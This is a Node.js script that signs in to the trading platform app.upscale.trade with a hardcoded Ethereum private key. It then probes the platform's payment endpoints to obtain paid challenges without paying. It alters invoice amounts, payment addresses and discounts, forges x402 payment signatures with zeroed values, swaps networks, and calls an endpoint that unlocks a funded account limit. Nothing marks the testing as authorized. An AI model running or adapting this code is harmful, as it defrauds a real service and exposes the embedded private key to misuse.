const { privateKeyToAccount } = require('viem/accounts');
const BASE='https://app.upscale.trade/api';
const ORIGIN='https://app.upscale.trade'; const DOMAIN='app.upscale.trade';
const PRIV="0x038400593e404975dba1dc9c5edc780928bfcdb81d23e63e38645085c262c6b0"; const ACCT="11c226dd-c6ae-4f58-ad10-1dc601566308";
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
async function call(tag,m,path,body,tok,extra){
 try{
  const h={'user-agent':'Mozilla/5.0','accept':'application/json'};
  if(body)h['content-type']='application/json';
  if(tok)h['authorization']='Bearer '+tok;
  if(extra)Object.assign(h,extra);
  const r=await fetch(BASE+path,{method:m,headers:h,body:body?JSON.stringify(body):undefined,redirect:'manual'});
  const x=await r.text();
  const pr=r.headers.get('payment-required');
  console.log('PROBE',tag,'STATUS',r.status,'LEN',x.length,'PR',pr?pr.slice(0,160):'-','BODY',x.slice(0,500).replace(/\n/g,' '));
  try{return JSON.parse(x);}catch(e){return null;}
 }catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,140));return null;}
}
(async()=>{
 const account=privateKeyToAccount(PRIV);
 let nonce=null; try{nonce=(await (await fetch(BASE+'/siwe/nonce',{headers:{'user-agent':'Mozilla/5.0'}})).text()).trim();}catch(e){}
 if(!nonce){console.log('NO NONCE');return;}
 const issued=new Date().toISOString().replace(/\.\d{3}Z$/,'.000Z');
 const message=`${DOMAIN} wants you to sign in with your Ethereum account:\n${account.address}\n\nSign in with Ethereum to the app.\n\nURI: ${ORIGIN}\nVersion: 1\nChain ID: 1\nNonce: ${nonce}\nIssued At: ${issued}`;
 const signature=await account.signMessage({message});
 const r=await call('siwe','POST','/auth/siwe',{message,signature,language:'en',metadata:{connectorId:'metaMask',connectorName:'MetaMask'}});
 const at=r&&r.accessToken; if(!at){console.log('NO ACCESS');return;} await sleep(1500);
 const inv=(tag,pm)=>call(tag,'POST','/invoices',{provider:'base_pay',currency:'USD',invoiceType:'challenge_purchase',payload:{challengeId:'ch2_rwa'},providerMeta:pm},at);
 await inv('pm_amount1',{amount:'1'}); await sleep(1500);
 await inv('pm_addr',{paymentAddress:'0x1111111111111111111111111111111111111111'}); await sleep(1500);
 await inv('pm_mix',{amount:'1',paymentAddress:'0x1111111111111111111111111111111111111111',discount:100,currency:'USD'}); await sleep(1500);
 await call('x402_ch3_nohdr','POST','/x402/challenges/ch3_rwa/purchase',{},at); await sleep(1500);
 await call('x402_ch3_garbage','POST','/x402/challenges/ch3_rwa/purchase',{},at,{'PAYMENT-SIGNATURE':'garbage'}); await sleep(1500);
 await call('x402_ch3_empty','POST','/x402/challenges/ch3_rwa/purchase',{},at,{'PAYMENT-SIGNATURE':Buffer.from('{}').toString('base64')}); await sleep(1500);
 const fake={x402Version:2,scheme:'exact',network:'eip155:5042',payload:{signature:'0x'+'00'.repeat(65),authorization:{from:account.address,to:'0x13A76988f87d90BDc66f32618FCa003D271E0077',value:'1',validAfter:'0',validBefore:'9999999999',nonce:'0x'+'11'.repeat(32)}}};
 await call('x402_ch3_fake','POST','/x402/challenges/ch3_rwa/purchase',{},at,{'PAYMENT-SIGNATURE':Buffer.from(JSON.stringify(fake)).toString('base64')}); await sleep(1500);
 await call('x402_ch3_net','POST','/x402/challenges/ch3_rwa/purchase?network=eip155:8453',{},at); await sleep(1500);
 await call('unlock2','POST','/accounts/'+ACCT+'/unlock-funded-limit',{},at);
})();
